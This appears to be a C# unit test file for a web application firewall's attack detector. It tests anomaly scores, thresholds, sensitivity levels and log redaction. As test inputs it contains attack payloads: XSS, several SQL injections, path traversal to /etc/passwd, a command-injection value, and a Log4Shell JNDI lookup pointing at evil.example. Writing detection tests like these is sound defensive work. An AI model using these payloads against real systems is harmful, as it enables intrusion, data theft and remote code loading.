using FASoft.Waf.Core.Configuration;
using FASoft.Waf.Core.Routing;
using FASoft.Waf.Engine;
using FASoft.Waf.Engine.Detection;
using FASoft.Waf.UnitTests.Engine;

namespace FASoft.Waf.UnitTests.Detection;

/// <summary>Step 67: every finding, anomaly scores, thresholds and sensitivity levels.</summary>
public class AnomalyScoringTests
{
    private static readonly AttackDetector Default = new(new AttackDetectionSettings());

    private static BodyInspectionPolicy Policy(int level = 1, int threshold = AttackDetectionSettings.DefaultThreshold) =>
        BodyInspectionPolicy.Default with { SensitivityLevel = level, Threshold = threshold };

    private static FakeRequest Query(string query) => new() { QueryString = query };

    private static DetectionResult Complete(FakeRequest request) => Default.Analyze(request, null, BodyInspectionPolicy.Default, complete: true);

    private static string Encoded(string value) => Uri.EscapeDataString(value);

    [Fact]
    public void Every_finding_of_a_request_is_returned_with_the_total_score()
    {
        var request = Query("a=" + Encoded("<script>alert(1)</script>") + "&b=" + Encoded("' OR '1'='1"));
        request.Headers["X-Test"] = "../../etc/passwd";

        var result = Complete(request);

        Assert.Equal(
            [AttackCategory.CrossSiteScripting, AttackCategory.SqlInjection, AttackCategory.PathTraversal],
            result.Findings.Select(f => f.Category));
        Assert.Equal((15, 5, true), (result.Score, result.Threshold, result.Blocks));
        Assert.Equal(AttackCategory.CrossSiteScripting, result.Deciding!.Category); // the first of the highest scores
        Assert.False(result.StoppedAtThreshold);
    }

    [Fact]
    public void A_blocked_request_is_inspected_up_to_the_value_that_reaches_the_threshold()
    {
        var request = Query("a=" + Encoded("<script>' OR '1'='1") + "&b=" + Encoded("' OR '1'='1"));
        request.Headers["X-Test"] = "../../etc/passwd";

        var result = Default.Analyze(request);

        // Every category of the value that blocks it, nothing after it.
        Assert.Equal([AttackCategory.SqlInjection, AttackCategory.CrossSiteScripting], result.Findings.Select(f => f.Category));
        Assert.Equal((10, true, true), (result.Score, result.Blocks, result.StoppedAtThreshold));
        Assert.Equal(4, Complete(request).Findings.Count);

        // Below the threshold, everything is inspected.
        var below = Default.Analyze(request, null, Policy(threshold: 100));
        Assert.Equal((4, false), (below.Findings.Count, below.StoppedAtThreshold));
    }

    [Fact]
    public void One_value_gives_one_finding_per_category()
    {
        var result = Default.Analyze(Query("q=" + Encoded("1' UNION SELECT password FROM users-- <script>")));

        Assert.Equal([AttackCategory.SqlInjection, AttackCategory.CrossSiteScripting], result.Findings.Select(f => f.Category));
    }

    [Fact]
    public void A_clean_request_has_no_findings_and_no_score()
    {
        var result = Default.Analyze(Query("page=2&sort=name"));

        Assert.Empty(result.Findings);
        Assert.Equal((0, false, false, null), (result.Score, result.Blocks, result.WouldBlock, result.Deciding));
        Assert.Null(Default.Inspect(Query("page=2&sort=name")));
    }

    [Fact]
    public void Findings_stop_at_the_maximum()
    {
        var query = string.Join('&', Enumerable.Range(0, 30).Select(i => $"p{i}=" + Encoded("<script>")));

        var result = Complete(Query(query));

        Assert.Equal(AttackDetector.MaxFindings, result.Findings.Count);
        Assert.True(result.IsCapped);
    }

    [Fact]
    public void Log_only_findings_are_kept_but_do_not_count()
    {
        var detector = new AttackDetector(new AttackDetectionSettings { JndiInjection = DetectionMode.LogOnly });
        var jndi = "a=" + Encoded("${jndi:ldap://evil.example/x}");

        var alone = detector.Analyze(Query(jndi));
        Assert.Equal((0, 5, false, true), (alone.Score, alone.TotalScore, alone.Blocks, alone.WouldBlock));
        Assert.True(detector.Inspect(Query(jndi))!.LogOnly);

        var withSql = detector.Analyze(Query(jndi + "&b=" + Encoded("' OR '1'='1")));
        Assert.Equal((5, true), (withSql.Score, withSql.Blocks));
        Assert.Equal(AttackCategory.SqlInjection, withSql.Deciding!.Category); // a finding that counts decides
        Assert.True(withSql.Findings[0].LogOnly);
    }

    [Fact]
    public void A_higher_threshold_lets_one_critical_finding_through()
    {
        var request = Query("q=" + Encoded("<script>alert(1)</script>"));

        var result = Default.Analyze(request, null, Policy(threshold: 6));

        Assert.Equal((5, false, false), (result.Score, result.Blocks, result.WouldBlock));
        Assert.True(Default.Inspect(request, null, Policy(threshold: 6))!.LogOnly);
    }

    [Fact]
    public void Two_notices_pass_and_three_are_blocked()
    {
        // Level 4: a lone tag is a notice (2). 2 + 2 = 4 stays below 5, 2 + 2 + 2 = 6 reaches it.
        var two = Default.Analyze(Query("a=" + Encoded("<b>") + "&b=" + Encoded("<i>")), null, Policy(level: 4));
        var three = Default.Analyze(Query("a=" + Encoded("<b>") + "&b=" + Encoded("<i>") + "&c=" + Encoded("<u>")), null, Policy(level: 4));

        Assert.All(two.Findings, f => Assert.Equal(AttackSeverity.Notice, f.Severity));
        Assert.Equal((4, false), (two.Score, two.Blocks));
        Assert.Equal((6, true), (three.Score, three.Blocks));
        Assert.Empty(Default.Analyze(Query("a=" + Encoded("<b>")), null, Policy(level: 1)).Findings);
    }

    [Theory]
    [InlineData("1' ORDER BY name")]
    [InlineData("1 and extractvalue(1,concat(0x7e,version()))")]
    [InlineData("<svg/x>")]
    [InlineData("a; id foo")]
    [InlineData("price $gt 5")]
    public void Level_2_catches_what_level_1_lets_through(string value)
    {
        var request = Query("q=" + Encoded(value));

        Assert.Empty(Default.Analyze(request, null, Policy(level: 1)).Findings);
        Assert.True(Default.Analyze(request, null, Policy(level: 2)).Blocks);
    }

    [Fact]
    public void A_route_overrides_the_level_and_threshold()
    {
        var global = new AttackDetectionSettings { SensitivityLevel = 2, Threshold = 10 };

        Assert.Equal((2, 10), (BodyInspectionPolicy.For(global, null).SensitivityLevel, BodyInspectionPolicy.For(global, null).Threshold));
        var route = BodyInspectionPolicy.For(global, new RouteInspectionOptions { SensitivityLevel = 3 });
        Assert.Equal((3, 10), (route.SensitivityLevel, route.Threshold));
        Assert.False(new RouteInspectionOptions { Threshold = 7 }.IsEmpty);
    }

    [Fact]
    public void The_global_level_is_used_without_a_policy()
    {
        var detector = new AttackDetector(new AttackDetectionSettings { SensitivityLevel = 2 });

        Assert.NotNull(detector.Inspect(Query("q=" + Encoded("1' ORDER BY 3"))));
    }

    [Fact]
    public void Every_signature_has_a_level_and_level_1_is_all_critical()
    {
        Assert.All(AttackSignatures.All, s => Assert.InRange(s.Level, AttackDetectionSettings.MinSensitivityLevel, AttackDetectionSettings.MaxSensitivityLevel));
        Assert.All(AttackSignatures.All.Where(s => s.Level == 1), s => Assert.Equal(AttackSeverity.Critical, s.Severity));
        for (var level = 2; level <= AttackDetectionSettings.MaxSensitivityLevel; level++)
        {
            Assert.True(AttackSignatures.AtLevel(level).Count() > AttackSignatures.AtLevel(level - 1).Count());
        }
    }

    [Fact]
    public void Findings_are_kept_for_the_log_without_secret_values()
    {
        var request = Query("q=" + Encoded("<script>"));
        request.Headers["Cookie"] = "pref=../../etc/passwd";
        var result = Complete(request);

        var json = LoggedFindings.Serialize(result.Findings, f => f.Location == RequestLocation.Cookie ? "(cookie value not logged)" : f.Snippet);
        var logged = LoggedFindings.Parse(json);

        Assert.Equal(2, logged.Count);
        Assert.Equal(("CrossSiteScripting", "xss-script-tag", "QueryString", "q", 5, true),
            (logged[0].Category, logged[0].Signature, logged[0].Location, logged[0].Name, logged[0].Score, logged[0].Counted));
        Assert.Equal(("Cookie", "pref", "(cookie value not logged)"), (logged[1].Location, logged[1].Name, logged[1].Snippet));
        Assert.DoesNotContain("passwd", json, StringComparison.Ordinal);
        Assert.Null(LoggedFindings.Serialize([], f => f.Snippet));
        Assert.Empty(LoggedFindings.Parse("not json"));
    }
}
